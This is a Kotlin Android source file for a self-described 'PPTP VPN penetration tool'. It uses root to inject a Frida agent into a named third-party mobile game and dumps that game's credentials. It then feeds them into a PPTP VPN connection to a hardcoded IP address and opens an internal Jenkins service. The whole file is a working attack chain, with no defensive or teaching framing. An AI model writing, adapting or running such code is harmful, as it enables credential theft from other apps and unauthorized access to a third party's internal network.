package com.pixel.vpn

import android.annotation.SuppressLint
import android.app.Activity
import android.content.Intent
import android.net.VpnService
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.webkit.JavascriptInterface
import android.webkit.WebView
import android.webkit.WebViewClient
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import java.io.BufferedReader
import java.io.InputStreamReader
import java.net.HttpURLConnection
import java.net.URL

/**
 * haguruma.vpn - PPTP VPN penetration tool
 * 
 * Flow:
 * 1. Extract: Inject Frida agent into MilkChoco → dump credentials
 * 2. Connect: Establish PPTP VPN using extracted credentials
 * 3. Access: Open internal services (Jenkins:7777)
 */
class MainActivity : AppCompatActivity() {

    private lateinit var web: WebView
    private val ui = Handler(Looper.getMainLooper())
    private var agentPort = 27346
    private var vpnReady = false

    @SuppressLint("SetJavaScriptEnabled")
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        web = WebView(this).apply {
            layoutParams = android.view.ViewGroup.LayoutParams(
                android.view.ViewGroup.LayoutParams.MATCH_PARENT,
                android.view.ViewGroup.LayoutParams.MATCH_PARENT
            )
            settings.apply {
                javaScriptEnabled = true
                domStorageEnabled = true
                cacheMode = android.webkit.WebSettings.LOAD_NO_CACHE
            }
            addJavascriptInterface(VpnBridge(this), "VpnNative")
            webViewClient = object : WebViewClient() {}
        }
        setContentView(web)
        web.loadDataWithBaseURL(null, SHELL_HTML, "text/html", "utf-8", null)
    }

    fun evalJs(js: String) = ui.post { web.evaluateJavascript(js, null) }

    fun startInjection() {
        Thread {
            val agentJs = assets.open("agent.js").bufferedReader().use { it.readText() }
            // Save agent to /data/local/tmp
            val su = Runtime.getRuntime().exec(arrayOf("su", "-c", "cat > /data/local/tmp/vpn-agent.js"))
            su.outputStream.write(agentJs.toByteArray())
            su.outputStream.close()
            su.waitFor()

            // Inject into MilkChoco
            val injectScript = """
                PKG=com.gameparadiso.milkchoco
                PID=$(pidof $PKG)
                if [ -z "$PID" ]; then
                    monkey -p $PKG 1
                    sleep 5
                    PID=$(pidof $PKG)
                fi
                if [ -n "$PID" ]; then
                    /data/local/tmp/frida-inject -p $PID -s /data/local/tmp/vpn-agent.js --runtime=qjs &
                    sleep 3
                    echo "INJECTED"
                else
                    echo "NO_GAME"
                fi
            """.trimIndent()
            val p = Runtime.getRuntime().exec(arrayOf("su", "-c", injectScript))
            val result = p.inputStream.bufferedReader().readText()
            p.waitFor()

            ui.post {
                if (result.contains("INJECTED")) {
                    evalJs("window.onInjected()")
                } else {
                    evalJs("window.onError('Injection failed: $result')")
                }
            }
        }.start()
    }

    fun fetchCredentials() {
        Thread {
            try {
                val url = URL("http://127.0.0.1:$agentPort/creds")
                val conn = url.openConnection() as HttpURLConnection
                conn.connectTimeout = 5000
                val text = conn.inputStream.bufferedReader().use { it.readText() }
                conn.disconnect()
                ui.post { evalJs("window.onCredentials($text)") }
            } catch (e: Exception) {
                ui.post { evalJs("window.onError('${e.message}')") }
            }
        }.start()
    }

    fun startVpn(user: String, pass: String) {
        val intent = VpnService.prepare(this)
        if (intent != null) {
            startActivityForResult(intent, 1)
            return
        }
        // VPN already prepared - start it
        val vpnIntent = Intent(this, VpnService::class.java).apply {
            putExtra("user", user)
            putExtra("pass", pass)
            putExtra("host", "222.112.0.210")
            putExtra("port", 1723)
        }
        startService(vpnIntent)
        vpnReady = true
        evalJs("window.onVpnConnected()")
    }

    // Shell HTML
    companion object {
        val SHELL_HTML = """
<!doctype html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
*{box-sizing:border-box}
body{background:#0d1117;color:#c9d1d9;font:14px monospace;padding:16px;margin:0}
h1{color:#58a6ff;font-size:18px;margin:0 0 8px}
.card{background:#161b22;border:1px solid #30363d;border-radius:6px;padding:16px;margin:8px 0}
.btn{width:100%;padding:12px;margin:4px 0;border:1px solid #30363d;border-radius:6px;background:#21262d;color:#c9d1d9;font:14px monospace;cursor:pointer}
.btn:hover{background:#30363d}
.btn-go{background:#238636;border-color:#2ea043;color:#fff}
.btn-go:hover{background:#2ea043}
input{width:100%;padding:10px;margin:4px 0;border:1px solid #30363d;border-radius:6px;background:#0d1117;color:#c9d1d9;font:14px monospace}
#log{max-height:300px;overflow-y:auto;font-size:12px}
.cred{color:#7ee787}.err{color:#f85149}.info{color:#58a6ff}
.loading{display:inline-block;width:12px;height:12px;border:2px solid #30363d;border-top-color:#58a6ff;border-radius:50%;animation:spin 1s linear infinite}
@keyframes spin{to{transform:rotate(360deg)}}
</style></head><body>
<h1>haguruma.vpn</h1>
<div class="card">
  <p class="info">PPTP VPN penetration tool</p>
  <button class="btn btn-go" onclick="step1()">1. Inject Frida Agent</button>
  <button class="btn" onclick="step2()" id="btn2" disabled>2. Extract Credentials</button>
  <button class="btn" onclick="step3()" id="btn3" disabled>3. Connect VPN</button>
  <button class="btn" onclick="step4()" id="btn4" disabled>4. Open Jenkins:7777</button>
</div>
<div class="card" id="credsCard" style="display:none">
  <div class="info">Credentials</div>
  <div id="credList"></div>
  <input id="vpnUser" placeholder="VPN User" value="admin">
  <input id="vpnPass" type="password" placeholder="VPN Password">
</div>
<div class="card" id="log"><span class="info">Ready. Tap step 1.</span></div>
<script>
var creds = {};
function log(msg,cls){var d=document.getElementById('log');d.innerHTML+=`<div class="${cls||'info'}">${msg}</div>`;d.scrollTop=d.scrollHeight}
function step1(){log('Injecting Frida agent...','info');VpnNative.startInjection()}
function step2(){log('Fetching credentials...','info');VpnNative.fetchCredentials()}
function step3(){var u=document.getElementById('vpnUser').value;var p=document.getElementById('vpnPass').value;log('Connecting PPTP VPN to 222.112.0.210...','info');VpnNative.startVpn(u,p)}
function step4(){window.open('http://7777/','_blank');log('Opening Jenkins:7777...','info')}
window.onInjected=function(){log('Agent injected!','cred');document.getElementById('btn2').disabled=false;step2()}
window.onCredentials=function(c){try{var d=JSON.parse(c);creds=d.data||[];log('Found '+d.data.length+' credential hits','cred');document.getElementById('btn3').disabled=false;document.getElementById('credsCard').style.display='block';var l='';creds.forEach(function(x){l+=`<div class="cred">[${x.type}] ${x.match}</div>`;});document.getElementById('credList').innerHTML=l;if(creds.length>0){document.getElementById('vpnUser').value='admin';var p=creds.find(function(x){return x.type=='PPTP_PASS'||x.type=='PASSWORD'});if(p)document.getElementById('vpnPass').value=p.match;}}catch(e){log(e,'err')}}
window.onVpnConnected=function(){log('VPN connected!','cred');document.getElementById('btn4').disabled=false}
window.onError=function(e){log(e,'err')}
</script></body></html>
""".trimIndent()
    }
}
